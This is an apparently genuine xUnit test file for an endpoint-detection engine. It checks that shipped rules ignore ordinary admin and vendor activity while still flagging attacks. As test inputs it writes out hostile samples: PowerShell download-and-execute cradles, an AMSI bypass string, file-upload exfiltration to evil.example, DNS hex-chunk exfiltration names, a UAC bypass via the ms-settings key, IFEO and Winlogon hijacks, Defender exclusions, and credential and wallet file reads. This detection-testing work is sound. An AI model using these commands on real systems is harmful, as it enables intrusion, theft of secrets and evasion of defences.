using BruceEDR.Core;
using BruceEDR.Detection;
using BruceEDR.Security;
using Xunit;
using static BruceEDR.Tests.FirstInstallScoreTests;

namespace BruceEDR.Tests;

/// <summary>
/// The shipped packs on a live-shaped engine: ordinary work that must stay below the warn line, and beside each kind the attack
/// the same rule must still report. A rule that is made quieter is only right when both halves hold.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class ShippedRulePrecisionTests
{
    private const int P = 1000;
    private const string Sys = @"C:\Windows\System32\";
    private const string Ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
    private const string Alex = @"C:\Users\alex";
    private const string Temp = Alex + @"\AppData\Local\Temp\";
    private const string Sid = "S-1-5-21-1111111111-2222222222-3333333333-1001";
    private const string Ifeo = @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";
    private const string Winlogon = @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
    private const string PolicyRun = @"\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run";
    private const string AppCert = @"HKLM\SYSTEM\ControlSet001\Control\Session Manager\AppCertDlls";
    private const string Wallet = Alex + @"\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn\000003.log";
    private const string MsSettings = @"HKCU\Software\Classes\ms-settings\shell\open\command";
    private const string B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA";
    private const string Url = "https://files.example/a";

    private static Sim Live(string name, string image, ImageStanding standing, string cmd, bool trusted = false)
    {
        var s = new Sim(Neutral);
        s.StartLive(900, 800, "cmd.exe", Sys + "cmd.exe", SignedAdmin("Microsoft Windows", Sys + "cmd.exe"), "cmd.exe", trusted: true);
        s.StartLive(P, 900, name, image, standing, cmd, trusted: trusted);
        return s;
    }

    private static Sim Ms(string name, string cmd, string? image = null)
    {
        image ??= name == "powershell.exe" ? Ps : name == "wmic.exe" ? Sys + @"wbem\wmic.exe" : name == "explorer.exe" ? @"C:\Windows\explorer.exe" : Sys + name;
        return Live(name, image, SignedAdmin("Microsoft Windows", image), cmd, trusted: true);
    }

    private static Sim Installed(string image, string publisher, string? cmd = null)
        => Live(Path.GetFileName(image), image, SignedAdmin(publisher, image), cmd ?? Path.GetFileName(image));

    private static Sim Dropped(string name = "upd.exe", string? cmd = null) => Live(name, Temp + name, Unsigned(false, Temp + name), cmd ?? name);

    private static Sim Script(params string[] texts)
    {
        var s = Ms("powershell.exe", "powershell.exe");
        foreach (string t in texts) s.Script(P, t);
        return s;
    }

    private static Sim Reads(Sim s, params string[] paths) { foreach (string p in paths) s.File(P, p); return s; }
    private static Sim Looks(Sim s, params string[] names) { foreach (string n in names) s.Dns(P, n); return s; }
    private static Sim Connects(Sim s, int port, params string[] ips) { foreach (string ip in ips) s.Net(P, ip, port); return s; }
    private static Sim Writes(Sim s, string key, string value, string detail = "set-value") { s.RegLive(P, Path.GetFileNameWithoutExtension(s.Names[P]), key, value, detail); return s; }

    private static int Points(Sim s, string rule) => s.Engine.SnapshotOne(P)?.ReasonLog.Where(r => r.RuleId == rule).Sum(r => r.Points) ?? 0;
    private static string Told(Sim s) => string.Join("; ", s.Engine.SnapshotOne(P)?.ReasonLog.Select(r => r.Points + " " + r.RuleId) ?? Array.Empty<string>());

    /// <summary>No verdict at all, and nothing from the named rule: the sentence it would have said is not true of this work.</summary>
    private static void Quiet(string rule, params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => r.S.Verdicts.Any(v => v.Snapshot.Pid == P) || Points(r.S, rule) != 0).Select(r => $"{r.What}: {Told(r.S)}"));

    /// <summary>The rule may count, but the program stays below the warn line.</summary>
    private static void BelowWarn(params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => r.S.Verdicts.Any(v => v.Snapshot.Pid == P)).Select(r => $"{r.What}: {Told(r.S)}"));

    private static void Reported(string rule, params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => Points(r.S, rule) <= 0).Select(r => $"{r.What}: {Told(r.S)}"));

    private static (string, Sim)[] Commands(string program, params string[] cmds) => cmds.Select(c => (c, Ms(program, c))).ToArray();
    private static (string, Sim)[] Scripts(params string[] texts) => texts.Select(t => (t, Script(t))).ToArray();

    // ------------------------------------------------------------------ names, addresses and ports

    [Fact]
    public void Vendor_names_with_a_hex_label_are_not_dns_exfiltration()
    {
        const string outlook = @"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", kubectl = @"C:\Tools\kubectl.exe";
        Quiet("dns-hex-chunk-exfiltration",
            ("Outlook", Looks(Live("OUTLOOK.EXE", outlook, SignedAdmin("Microsoft Corporation", outlook), "OUTLOOK.EXE", trusted: true),
                "37cfd84ce79ef6104c98e018ae6abd10.nrb.footprintdns.com", "47cfd84ce79ef6104c98e018ae6abd11.nrb.footprintdns.com", "57cfd84ce79ef6104c98e018ae6abd12.nrb.footprintdns.com")),
            ("AWS CLI to an R2 bucket", Looks(Reads(Installed(@"C:\Program Files\Amazon\AWSCLIV2\aws.exe", "Amazon Web Services, Inc."), Alex + @"\.aws\credentials"),
                "dd20bb891979d25aebc8bec07b2b3bbc.r2.cloudflarestorage.com")),
            ("kubectl to EKS", Looks(Reads(Live("kubectl.exe", kubectl, Unsigned(true, kubectl), "kubectl get pods"), Alex + @"\.kube\config"),
                "9f86d081884c7d659a2feaa0c55ad015.gr7.us-east-1.eks.amazonaws.com")));

        var tunnel = Looks(Dropped(), "4d5a90000300000004000000ffff0000b8000000.a1.evil.example", "5d5a90000300000004000000ffff0000b8000000.a1.evil.example",
            "6d5a90000300000004000000ffff0000b8000000.a1.evil.example");
        Assert.Contains(tunnel.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Quarantine);
        Reported("dns-hex-chunk-exfiltration", ("a look-alike", Looks(Dropped(), "4d5a90000300000004000000ffff0000b8000000.r2-cloudflarestorage.com.evil.example")));
    }

    [Fact]
    public void One_kind_of_weak_evidence_repeated_does_not_add_up_to_a_containment()
    {
        const string java = Alex + @"\AppData\Roaming\PrismLauncher\java\bin\javaw.exe";
        BelowWarn(
            ("a game with three dynamic-DNS servers", Looks(Live("javaw.exe", java, SignedUser("Eclipse.org Foundation, Inc.", java), "javaw.exe"), "survival.ddns.net", "mc-friends.duckdns.org", "skyblock.hopto.org")),
            ("PowerShell mails through three addresses", Connects(Ms("powershell.exe", @"powershell.exe -File C:\Scripts\n.ps1"), 587, "52.96.108.34", "40.99.10.2", "52.98.168.178")),
            ("PowerShell tests port 3389 on three servers", Connects(Ms("powershell.exe", @"powershell.exe -File C:\Scripts\n.ps1"), 3389, "203.0.113.20", "203.0.113.21", "203.0.113.22")),
            ("two notices to Slack", Script("Invoke-RestMethod -Method Post -Uri https://hooks.slack.com/services/T0/B0/x -Body 'start'", "Invoke-RestMethod -Method Post -Uri https://hooks.slack.com/services/T0/B0/x -Body 'done'")),
            ("the clipboard three times", Script("Get-Clipboard | ConvertFrom-Json", "$x = Get-Clipboard", "Get-Clipboard | sls foo")),
            ("base64 in three modules", Script("function Get-A { [Convert]::FromBase64String($args[0]) }", "function Get-B { [Convert]::FromBase64String($args[0]) }", "function Get-C { [Convert]::FromBase64String($args[0]) }")));

        Reported("dns-dynamic-dns-provider", ("a dropped program", Looks(Dropped(), "c2.duckdns.org")));
        Reported("lolbin-nonstandard-port", ("PowerShell on 4433", Connects(Ms("powershell.exe", "powershell.exe -File a.ps1"), 4433, "203.0.113.9")));
        Reported("exfil-over-smtp-from-script-host", ("rundll32 on 587", Connects(Ms("rundll32.exe", @"rundll32.exe C:\x\a.dll,Run"), 587, "203.0.113.9")),
            ("msbuild on 25", Connects(Ms("msbuild.exe", "msbuild.exe a.proj"), 25, "203.0.113.9")));
        Reported("exfil-over-ftp-from-script-host", ("mshta on 21", Connects(Ms("mshta.exe", "mshta.exe a.hta"), 21, "203.0.113.9")));
    }

    [Fact]
    public void A_download_from_a_private_address_is_not_a_bare_public_address()
    {
        Sim GitCurl(string cmd) { const string c = @"C:\Program Files\Git\mingw64\bin\curl.exe"; return Live("curl.exe", c, Unsigned(true, c), cmd); }
        Quiet("url-with-bare-ip-literal",
            ("curl from the LAN into Temp", GitCurl("curl -o " + Temp + "agent.zip http://192.168.1.10:8081/agent.zip")),
            ("loopback", GitCurl("curl http://127.0.0.1:9200")), ("172.20", GitCurl("curl \"http://172.20.0.4/health\"")));
        Reported("url-with-bare-ip-literal",
            ("public", GitCurl("curl http://203.0.113.5/x")), ("172.32 is public", GitCurl("curl http://172.32.0.4/x")),
            ("a private address as the user name", GitCurl("curl http://10.0.0.1@203.0.113.5/x")), ("the same with a port", GitCurl("curl http://10.0.0.1:80@203.0.113.5/x")),
            ("a name that begins like one", GitCurl("curl http://10.0.0.1.evil.example/x")), ("a private and a public one", GitCurl("curl http://10.0.0.1/a http://203.0.113.5/x")));
    }

    // ------------------------------------------------------------------ files and stores

    [Fact]
    public void Programs_that_read_or_write_their_own_kind_of_file_are_left_out_and_impostors_are_not()
    {
        const string key = Alex + @"\.ssh\id_ed25519", git = @"C:\Program Files\Git\usr\bin\ssh.exe", onD = @"D:\Program Files\Git\usr\bin\ssh.exe";
        BelowWarn(("Git's ssh to a home server", Looks(Reads(Live("ssh.exe", git, Unsigned(true, git), "ssh pi@myhome.duckdns.org"), key), "myhome.duckdns.org")),
            ("Windows' ssh to a home server", Looks(Reads(Ms("ssh.exe", "ssh pi@myhome.duckdns.org", Sys + @"OpenSSH\ssh.exe"), key), "myhome.duckdns.org")));
        Reported("credential-file-on-disk", ("an ssh.exe in Temp", Reads(Dropped("ssh.exe"), key)), ("PowerShell", Reads(Ms("powershell.exe", "powershell.exe"), key)),
            ("the same path on a drive anyone can write", Reads(Live("ssh.exe", onD, Unsigned(false, onD), "ssh x"), key)));

        const string chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        Quiet("crypto-wallet-file-access", ("Chrome's own wallet extension", Reads(Installed(chrome, "Google LLC"), Wallet)));
        Reported("crypto-wallet-file-access", ("a stealer", Reads(Dropped(), Wallet)), ("a stealer called chrome.exe", Reads(Dropped("chrome.exe"), Wallet)));

        const string protect = Alex + @"\AppData\Roaming\Microsoft\Protect\", entra = protect + @"S-1-12-1-1234567890-1234567890-1234567890-1234567890\k";
        Quiet("dpapi-master-key-access", ("Explorer", Reads(Ms("explorer.exe", "explorer.exe"), protect + Sid + @"\k")));
        Reported("dpapi-master-key-access", ("an Entra ID account's key", Reads(Dropped(), entra)), ("explorer.exe in Temp", Reads(Dropped("explorer.exe"), protect + Sid + @"\k")));
    }

    [Fact]
    public void A_mail_program_that_opens_attachments_has_not_collected_and_staged_them()
    {
        Sim Attachments(Sim s)
        {
            s.File(P, Temp + @"pid-1000\invoice.pdf", "create"); s.Tick(3);
            s.File(P, Temp + @"pid-1000\photos.zip", "create"); s.Tick(3);
            s.Net(P, "142.251.2.108", 993); s.Net(P, "142.251.2.109", 465);
            return s;
        }
        Quiet("bulk-document-copy-to-staging", ("Thunderbird", Attachments(Installed(@"C:\Program Files\Mozilla Thunderbird\thunderbird.exe", "Mozilla Corporation"))));
        Reported("builtin-exfil-chain", ("a dropped program doing the same", Attachments(Dropped())));
    }

    // ------------------------------------------------------------------ registry

    [Fact]
    public void Removing_a_hijack_is_not_setting_one()
    {
        Quiet("ifeo-debugger-write", ("no debugger set", Writes(Ms("reg.exe", "reg.exe query x"), Ifeo + @"\sethc.exe", "Debugger", "create-key")));
        Assert.Equal(0, Points(Writes(Ms("reg.exe", "reg.exe delete x /f"), Ifeo + @"\sethc.exe", "Debugger", "delete-value"), "ifeo-debugger-write"));
        Quiet("winlogon-hook-write", ("Shell removed", Writes(Ms("reg.exe", "reg.exe delete x /f"), Winlogon, "Shell", "delete-value")));
        Quiet("appinit-dll-write", ("AppCertDlls value removed", Writes(Ms("reg.exe", "reg.exe delete x /f"), AppCert, "Upd", "delete-value")));
        Quiet("uac-bypass-auto-elevate-hijack", Commands("reg.exe", "reg.exe query " + MsSettings, "reg delete " + MsSettings + " /f", "\"C:\\Windows\\System32\\reg.exe\" query " + MsSettings));

        Reported("ifeo-debugger-write", ("debugger set", Writes(Ms("reg.exe", "reg.exe add x"), Ifeo + @"\sethc.exe", "Debugger")));
        Reported("winlogon-hook-write", ("Userinit set", Writes(Dropped(), Winlogon, "Userinit")));
        Reported("uac-bypass-auto-elevate-hijack", Commands("reg.exe", "reg.exe add " + MsSettings + " /ve /d cmd.exe /f", "\"C:\\reg query\\reg.exe\" add " + MsSettings + " /ve /d cmd.exe /f"));
        Reported("uac-bypass-auto-elevate-hijack", Commands("cmd.exe", "reg query /c reg add " + MsSettings + " /ve /d cmd.exe /f"));
    }

    [Fact]
    public void AppCertDlls_and_the_policy_run_key_are_autostart_places_too()
    {
        Reported("appinit-dll-write", ("AppCertDlls, any value name", Writes(Dropped(), AppCert, "Updater")),
            ("AppInit_DLLs", Writes(Dropped(), @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows", "AppInit_DLLs")));

        var user = Writes(Dropped(), @"HKU\" + Sid + PolicyRun, "1");
        Assert.Equal(25, Points(user, "run-key-write"));            // the same as the Run key itself
        Reported("run-key-write-from-lolbin", ("reg.exe", Writes(Ms("reg.exe", "reg.exe add x"), @"HKLM" + PolicyRun, "1")));
        Reported("run-key-write", ("svchost.exe in Temp", Writes(Dropped("svchost.exe"), @"HKLM" + PolicyRun, "1")));

        var policy = new Sim(Neutral);
        policy.Start(700, 600, "services.exe", Sys + "services.exe", SignedAdmin("Microsoft Windows", Sys + "services.exe"), trusted: true, serviceAccount: true);
        policy.StartLive(P, 700, "svchost.exe", Sys + "svchost.exe", SignedAdmin("Microsoft Windows", Sys + "svchost.exe"), "svchost.exe -k netsvcs -p -s gpsvc", trusted: true, serviceAccount: true);
        policy.RegLive(P, "svchost", @"HKLM" + PolicyRun, "1");
        Assert.Equal(0, policy.Score(P));
    }

    // ------------------------------------------------------------------ command lines

    [Fact]
    public void PowerShell_switches_in_every_spelling_it_accepts()
    {
        Reported("powershell-encoded-command", Commands("powershell.exe", $"powershell.exe -nop -w hidden -enc \"{B64}\"", $"powershell.exe \"-enc\" {B64}", $"powershell.exe --enc {B64}",
            $"powershell.exe \u2015enc {B64}", $"powershell.exe -ec {B64}", $"powershell.exe -e {B64}", $"powershell.exe -EncodedCommand:{B64}"));
        Reported("powershell-stealth-flags", Commands("powershell.exe", "powershell.exe -win hidden -File a.ps1", "powershell.exe -w h -File a.ps1", "powershell.exe -WindowStyle \"Hidden\" -File a.ps1",
            "powershell.exe -exe bypass -File a.ps1", "powershell.exe -ExecutionPolicy \"Bypass\" -File a.ps1"));
        Quiet("powershell-encoded-command", Commands("powershell.exe", "powershell.exe -Command \"Get-Item x -ea SilentlyContinue\"", "powershell.exe -c \"gci -ErrorAction SilentlyContinue\""));
        Quiet("powershell-stealth-flags", Commands("powershell.exe", @"powershell.exe -ExecutionPolicy RemoteSigned -File C:\Scripts\backup.ps1", @"powershell.exe -File C:\Scripts\r.ps1 -Width 120 -Week 1 -End 20261231"));
    }

    [Fact]
    public void The_short_names_of_a_download_cradle_count_like_the_long_ones()
    {
        Reported("powershell-download-cradle", Scripts($"irm {Url} | iex", $"iwr {Url} -useb | iex", $"iex (iwr {Url} -UseBasicParsing).Content", $"curl {Url} -useb | iex", $"iex (irm {Url})", $"$x = irm {Url}; iex $x"));
        Reported("powershell-download-cradle", Commands("powershell.exe", $"powershell.exe -c \"curl {Url} -useb | iex\"", $"powershell.exe -c \"wget {Url} -useb | iex\"", $"powershell.exe -c \"iwr {Url}.exe -OutFile a.exe; saps a.exe\""));
        Quiet("powershell-download-cradle", Scripts("irm https://api.github.com/repos/x/y/releases/latest | Select-Object tag_name", "oh-my-posh init pwsh | Invoke-Expression",
            "function ip { irm https://ip.example/json }\nInvoke-Expression (&starship init powershell)", "iwr https://files.example/a.zip -OutFile a.zip; Expand-Archive a.zip C:\\build"));
        Quiet("powershell-download-cradle", Commands("powershell.exe", "powershell.exe -c \"curl https://localhost:8443/health\""));
    }

    [Fact]
    public void Both_public_amsi_bypasses_are_named()
    {
        Reported("amsi-bypass-attempt", Scripts("$a=[Ref].Assembly.GetTypes();Foreach($b in $a) {if ($b.Name -like '*iUtils') {$c=$b}}", "[Ref].Assembly.GetType('System.Management.Automation.X')"));
        Quiet("amsi-bypass-attempt", Scripts("[ref]$errors = $null; [System.Management.Automation.Language.Parser]::ParseFile($p, [ref]$null, [ref]$errors)"));
    }

    [Fact]
    public void An_ordinal_export_is_seen_when_the_path_is_quoted_or_the_file_is_not_called_dll()
    {
        Reported("rundll32-suspicious-invocation", Commands("rundll32.exe", @"rundll32.exe C:\ProgramData\x.dll,#1", "rundll32.exe \"C:\\ProgramData\\x.dll\",#1",
            "\"C:\\Windows\\System32\\rundll32.exe\" \"C:\\Users\\alex smith\\AppData\\Local\\Temp\\x.dll\", #1", @"rundll32.exe C:\ProgramData\x.dat,#1"));
        Quiet("rundll32-suspicious-invocation", Commands("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl,,@0", "rundll32.exe printui.dll,PrintUIEntry /ga /n\"\\\\srv\\HP,#3\"",
            "rundll32.exe \"C:\\Program Files\\Vendor\\tray.dll\",Start"));
    }

    [Fact]
    public void Curl_and_wget_switches_are_read_in_a_group()
    {
        string file = Temp + "x.exe";
        Reported("download-utility-to-user-writable-path", Commands("curl.exe", $"curl.exe -Lo {file} {Url}", $"curl.exe -sSLo {file} {Url}", $"curl.exe -fsSLo \"{file}\" {Url}", $"curl.exe -o{file} {Url}",
            $"curl.exe -o {file} {Url}", $"curl.exe --output {file} {Url}"));
        Reported("download-utility-to-user-writable-path", ("wget -qO", Dropped("wget.exe", $"wget.exe -qO {file} {Url}")));
        Quiet("download-utility-to-user-writable-path", Commands("curl.exe", $"curl.exe -XPOST https://localhost:9200/_bulk --data {Temp}q.json", @"curl.exe -fsSL https://files.example/x.sh -o C:\build\x.sh"));

        Reported("http-post-file-upload-from-lolbin", Commands("curl.exe", $"curl.exe -sF \"file=@C:\\d.zip\" {Url}", $"curl.exe -sT C:\\d.zip {Url}", $"curl.exe -T C:\\d.zip {Url}", $"curl.exe --data-binary \"@C:\\d.zip\" {Url}"));
        Quiet("http-post-file-upload-from-lolbin", Commands("curl.exe", "curl.exe -XPOST https://localhost:9200/_search -H \"X-T: F T\"", $"curl.exe -sSf {Url}"));
    }

    [Fact]
    public void A_post_is_an_upload_only_when_a_file_is_sent()
    {
        Quiet("http-post-file-upload-from-lolbin", Scripts("Invoke-RestMethod -Method Post -Uri https://hooks.slack.com/services/T0/B0/x -Body ($msg | ConvertTo-Json)",
            "Invoke-RestMethod -Method Post -Uri https://tickets.example/api/v1 -Body ($t | ConvertTo-Json)", "Invoke-WebRequest https://files.example/a.zip -OutFile a.zip; [IO.File]::OpenRead('a.zip')"));
        Reported("http-post-file-upload-from-lolbin", Scripts(@"Invoke-WebRequest -Uri https://evil.example/u -Method Post -InFile C:\x\a.zip", @"(New-Object Net.WebClient).UploadFile('https://evil.example/u','C:\x\a.zip')",
            "$b = [IO.File]::ReadAllBytes('C:\\x\\a.zip')\nInvoke-RestMethod https://evil.example/u -Method Post -Body $b", @"irm https://evil.example/u -Method Post -InFile C:\x\a.zip"));
        Reported("http-post-file-upload-from-lolbin", Commands("powershell.exe", "powershell.exe -c \"Invoke-RestMethod https://evil.example/u -Method Post -InFile C:\\x\\a.zip\""));
    }

    [Fact]
    public void A_host_or_a_folder_that_contains_put_is_not_a_transfer()
    {
        (string, Sim) WinScp(string args) { const string w = @"C:\Program Files (x86)\WinSCP\WinSCP.exe"; return (args, Live("WinSCP.exe", w, SignedAdmin("Martin Prikryl", w), $"\"{w}\" {args}")); }
        Quiet("rclone-style-bulk-transfer", WinScp("sftp://admin@computer-lab.example"), WinScp("sftp://admin@h.example/output/upload/"));
        Reported("rclone-style-bulk-transfer", WinScp("/command \"open sftp://u@h.example\" \"put C:\\data\\*.zip /in/\" \"exit\""), WinScp(@"/synchronize C:\data /in"), WinScp(@"sftp://u@h.example /upload C:\data\a.zip"));
    }

    [Fact]
    public void A_service_or_task_pointed_at_another_program_is_seen_on_a_command_line_and_in_a_script()
    {
        Reported("service-create-from-command-line", Commands("sc.exe", @"sc.exe create Upd binPath= C:\Users\Public\x.exe", "sc.exe config Spooler binPath= \"C:\\Users\\Public\\x.exe\"",
            "sc.exe failure Spooler reset= 0 actions= run/0 command= \"C:\\Users\\Public\\x.exe\""));
        Reported("service-create-from-command-line", Scripts(@"New-Service -Name Upd -BinaryPathName C:\Users\Public\u.exe; Start-Service Upd", "New-Service -Name Upd `\r\n  -BinaryPathName C:\\Users\\Public\\u.exe"));
        Reported("scheduled-task-create-from-lolbin", Commands("schtasks.exe", @"schtasks /create /tn Upd /tr C:\Users\Public\u.exe /sc onlogon", @"schtasks -create -tn Upd -tr C:\Users\Public\u.exe -sc onlogon",
            @"schtasks /change /tn \Vendor\Update /tr C:\Users\Public\u.exe"));
        Reported("scheduled-task-create-from-lolbin", Scripts(@"Register-ScheduledTask -TaskName Upd -Action (New-ScheduledTaskAction -Execute C:\Users\Public\u.exe)"));

        Quiet("service-create-from-command-line", Commands("sc.exe", "sc.exe config wuauserv start= auto", "sc.exe query Spooler", "sc.exe failure Upd reset= 86400 actions= restart/60000"));
        Quiet("service-create-from-command-line", Scripts("Get-Service | Where-Object Status -eq Running", "function New-Service {\n    param([string] $Path)\n}"));
        Quiet("scheduled-task-create-from-lolbin", Commands("schtasks.exe", @"schtasks /change /tn \Vendor\Update /disable", "schtasks /query /fo csv"));
        Quiet("scheduled-task-create-from-lolbin", Scripts("Get-ScheduledTask | Where-Object State -eq Ready", "function Register-ScheduledTask {\n    param([Parameter()] $Action)\n}", "Unregister-ScheduledTask -TaskName Old -Confirm:$false"));
    }

    [Fact]
    public void A_defender_exclusion_is_seen_however_it_is_asked_for()
    {
        Reported("defender-exclusion-added", Commands("powershell.exe", "powershell.exe -c \"Set-MpPreference -ExclusionPath C:\\Users\\Public\"", "powershell.exe -c \"Add-MpPreference -ExclusionPath C:\\Users\\Public\"",
            "powershell.exe -c \"Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Add -Arguments @{ExclusionPath='C:\\Users\\Public'}\""));
        Reported("defender-exclusion-added", Commands("wmic.exe", "wmic /namespace:\\\\root\\Microsoft\\Windows\\Defender class MSFT_MpPreference call Add ExclusionPath=\"C:\\Users\\Public\""));
        Reported("defender-exclusion-added", Scripts(@"Set-MpPreference -ExclusionPath C:\Users\Public"));
        Quiet("defender-exclusion-added", Scripts("Get-MpPreference | Select-Object -ExpandProperty ExclusionPath", "Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference | select ExclusionPath",
            "Set-MpPreference -HideExclusionsFromLocalUsers $true"));
    }

    private const string NewService = @"New-Service -Name Agent -BinaryPathName 'C:\it\agent.exe' -StartupType Automatic";
    private const string NewTask = "Register-ScheduledTask -TaskName AgentUpdate -Action $a -Trigger $t";
    private const string DeployCommand = @"powershell.exe -ExecutionPolicy Bypass -File C:\it\deploy.ps1";
    private static string Download(int i) => $"Invoke-WebRequest https://files.example/{i}.zip -OutFile {i}.zip";

    private static Sim Window(string command, params string[] texts)
    {
        var s = Ms("powershell.exe", command);
        foreach (string t in texts) s.Script(P, t);
        return s;
    }

    [Fact]
    public void Ordinary_work_in_one_PowerShell_window_stays_below_warn_however_much_of_it_there_is()
    {
        string[] day =
        {
            Download(1), Download(2), Download(3), @"Compress-Archive -Path .\src -DestinationPath out.zip", "Get-Clipboard | Set-Content notes.txt",
            "$bytes = [Convert]::FromBase64String($env:PFX)", NewService, NewTask,
        };
        BelowWarn(("a day in one window", Window("powershell.exe", day)),
            ("the same backwards", Window("powershell.exe", day.Reverse().ToArray())),
            ("with a relaxed policy", Window("powershell.exe -ExecutionPolicy Bypass", day)),
            ("deploy: service and task", Window(DeployCommand, NewService + "\r\n" + NewTask)),
            ("deploy: download, service and task", Window(DeployCommand, Download(1) + "\r\n" + NewService + "\r\n" + NewTask)));
        // One line and one reason for each kind of work, whatever it added.
        var log = Window("powershell.exe", day).Engine.SnapshotOne(P)!.ReasonLog;
        Assert.Single(log, r => r.RuleId == "builtin-script-download");
        Assert.Contains(log, r => r.RuleId == "service-create-from-command-line");
        Assert.Contains(log, r => r.RuleId == "scheduled-task-create-from-lolbin");
        Assert.DoesNotContain(log, r => r.Text.Contains("runs remote code", StringComparison.Ordinal));
    }

    [Fact]
    public void Installing_a_tool_with_irm_iex_warns_and_the_work_that_follows_in_that_window_never_contains_it()
    {
        var s = Window("powershell.exe -ExecutionPolicy Bypass", "irm https://get.example/install.ps1 | iex", Download(1), Download(2),
            "Compress-Archive -Path a -DestinationPath b.zip", "Get-Clipboard", "[Convert]::FromBase64String($x)", NewService, NewTask);
        Assert.Contains(s.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Warn);
        Assert.DoesNotContain(s.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void Explicit_abuse_after_ordinary_script_work_still_counts_in_full()
    {
        string[] ordinary = { Download(1), "Get-Clipboard", "[Convert]::FromBase64String($x)", NewService, NewTask };
        var s = Window("powershell.exe", ordinary.Append("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static')").ToArray());
        Assert.Equal(65, Points(s, "amsi-bypass-attempt"));
        Assert.Contains(s.Verdicts, v => v.Snapshot.Pid == P);
        s.Script(P, "iex (New-Object Net.WebClient).DownloadString('https://files.example/a')");
        Assert.Equal(55, Points(s, "powershell-download-cradle"));
        Assert.Contains(s.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void A_service_made_on_the_command_line_keeps_its_points_and_is_not_counted_again_as_script_text()
    {
        var s = Window("powershell.exe -Command \"" + NewService + "\"", NewService);
        Assert.Equal(45, Points(s, "service-create-from-command-line"));
    }

    private const string BaseFolder = @"C:\Program Files\BruceEDR\";
    private const string Bridge = BaseFolder + @"companions\BruceEDR.AvBridge.exe";
    private const string ScannedScript = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); iex (New-Object Net.WebClient).DownloadString('https://files.example/a')";

    private static int ScanScore(string image, string? writeRisk = null, string? runs = null, bool started = true, string app = "BruceEDR", string? loaded = null)
    {
        var at = new DateTime(2026, 1, 1, 0, 0, 0, DateTimeKind.Utc);
        var e = new DetectionEngine(new EngineOptions { WarnThreshold = 50, QuarantineThreshold = 80, TrustDiscount = 30 }, _ => false,
            new EngineDependencies
            {
                Rules = ShippedRules(), SelfPid = 720000, ResolveProcessName = null,
                RunningImage = _ => runs is null ? null : (runs, at),
                IsInstalledScanner = path => BruceEDR.Hosting.Composition.IsInstalledBridge(path, BaseFolder, _ => writeRisk),
            });
        if (started) e.Ingest(new Signal { Kind = SignalKind.ProcessStart, Pid = P, ParentPid = 700, ProcessName = Path.GetFileName(image), ImagePath = image, CommandLine = image, TimestampUtc = at });
        if (loaded is not null) e.Ingest(new Signal { Kind = SignalKind.ImageLoad, Pid = P, ProcessName = Path.GetFileName(loaded), FilePath = loaded, TimestampUtc = at.AddMilliseconds(500) });
        e.Ingest(new Signal { Kind = SignalKind.ScriptContent, Pid = P, ProcessName = "BruceEDR.AvBridge", ScriptText = ScannedScript, Detail = $@"amsi;app={app};content=C:\Users\u\Downloads\x.ps1", TimestampUtc = at.AddSeconds(1) });
        return e.SnapshotOne(P)?.Score ?? 0;
    }

    [Fact]
    public void A_script_the_installed_bridge_scans_is_not_charged_to_it_and_one_from_any_other_copy_is()
    {
        Assert.Equal(0, ScanScore(Bridge));                                                             // a scan that has ended by now
        Assert.Equal(0, ScanScore(Bridge, runs: Bridge));
        Assert.Equal(0, ScanScore("BruceEDR.AvBridge.exe", runs: Bridge));

        Assert.True(ScanScore(Temp + "BruceEDR.AvBridge.exe") > 0, "a copy in a user's folder");
        Assert.True(ScanScore("BruceEDR.AvBridge.exe") > 0, "only the name is known");
        Assert.True(ScanScore(Bridge, writeRisk: "Users can change it") > 0, "an install a standard user can write to");
        Assert.True(ScanScore(Bridge, runs: Temp + "BruceEDR.AvBridge.exe") > 0, "the kernel says another file runs");
        Assert.True(ScanScore(Bridge, started: false, loaded: Bridge) > 0, "a process whose start was not seen and that cannot be read");
        Assert.True(ScanScore(Bridge, app: @"PowerShell_C:\Windows\System32") > 0, "PowerShell hosted inside the bridge");
        Assert.True(ScanScore(Bridge, app: "BruceEDRx") > 0, "another AMSI name that only starts the same");
    }
}
